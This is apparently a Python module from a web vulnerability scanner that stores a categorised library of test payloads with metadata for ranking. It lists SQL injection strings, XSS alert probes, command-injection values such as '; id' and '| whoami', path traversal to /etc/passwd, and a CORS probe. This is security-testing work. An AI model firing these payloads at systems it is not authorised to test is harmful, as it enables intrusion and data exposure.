"""
payload_library.py
Bank of context-aware payloads organized by vulnerability category.
Each payload carries metadata so the recommender can filter/rank,
not just dump a static list. Satisfies F3.3 (banque de payloads
organisee et regulierement mise a jour).
"""

PAYLOAD_LIBRARY = {

    "SQL Injection": [
        {"payload": "'", "type": "syntax_probe", "risk": "low",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "' OR '1'='1", "type": "auth_bypass", "risk": "medium",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "' OR 1=1 --", "type": "auth_bypass", "risk": "medium",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "' UNION SELECT NULL-- ", "type": "union_probe", "risk": "high",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "'; WAITFOR DELAY '0:0:5'--", "type": "time_based", "risk": "high",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "' AND SLEEP(5)-- ", "type": "time_based", "risk": "high",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
    ],

    "XSS": [
        {"payload": "<script>alert(1)</script>", "type": "reflected_probe", "risk": "low",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "<img src=x onerror=alert(1)>", "type": "reflected_probe", "risk": "low",
         "context": ["query", "body_or_header"], "method": ["GET", "POST"]},
        {"payload": "\"><svg/onload=alert(1)>", "type": "attribute_break", "risk": "medium",
         "context": ["query"], "method": ["GET"]},
        {"payload": "javascript:alert(1)", "type": "uri_scheme", "risk": "low",
         "context": ["query"], "method": ["GET"]},
    ],

    "Command Injection": [
        {"payload": "; id", "type": "unix_chain", "risk": "high",
         "context": ["body_or_header", "query"], "method": ["GET", "POST"]},
        {"payload": "| whoami", "type": "unix_pipe", "risk": "high",
         "context": ["body_or_header", "query"], "method": ["GET", "POST"]},
        {"payload": "`sleep 5`", "type": "time_based", "risk": "high",
         "context": ["body_or_header", "query"], "method": ["GET", "POST"]},
        {"payload": "& ping -n 5 127.0.0.1 &", "type": "windows_chain", "risk": "high",
         "context": ["body_or_header", "query"], "method": ["GET", "POST"]},
    ],

    "Access Control": [
        {"payload": "../../../../etc/passwd", "type": "unix_traversal", "risk": "medium",
         "context": ["query", "body_or_header"], "method": ["GET"]},
        {"payload": "..\\..\\..\\windows\\win.ini", "type": "windows_traversal", "risk": "medium",
         "context": ["query", "body_or_header"], "method": ["GET"]},
        {"payload": "....//....//etc/passwd", "type": "filter_bypass", "risk": "medium",
         "context": ["query"], "method": ["GET"]},
    ],

    "Authentication/Session": [
        {"payload": "Secure flag check", "type": "cookie_audit", "risk": "info",
         "context": ["body_or_header"], "method": ["GET", "POST"]},
        {"payload": "HttpOnly flag check", "type": "cookie_audit", "risk": "info",
         "context": ["body_or_header"], "method": ["GET", "POST"]},
        {"payload": "SameSite attribute check", "type": "cookie_audit", "risk": "info",
         "context": ["body_or_header"], "method": ["GET", "POST"]},
    ],

    "Security Header": [
        {"payload": "Content-Security-Policy audit", "type": "header_audit", "risk": "info",
         "context": ["body_or_header"], "method": ["GET"]},
        {"payload": "X-Frame-Options audit (clickjacking)", "type": "header_audit", "risk": "info",
         "context": ["body_or_header"], "method": ["GET"]},
    ],

    "Security Configuration": [
        {"payload": "Origin: https://evil.test", "type": "cors_probe", "risk": "medium",
         "context": ["body_or_header"], "method": ["GET", "OPTIONS"]},
    ],

    "CSRF": [
        {"payload": "Forged request without anti-CSRF token", "type": "csrf_poc", "risk": "medium",
         "context": ["body_or_header", "query"], "method": ["GET", "POST"]},
        {"payload": "Replay request with token stripped", "type": "csrf_poc", "risk": "medium",
         "context": ["body_or_header"], "method": ["POST"]},
        {"payload": "Cross-origin auto-submitting form PoC", "type": "csrf_poc", "risk": "medium",
         "context": ["body_or_header"], "method": ["POST"]},
    ],
}
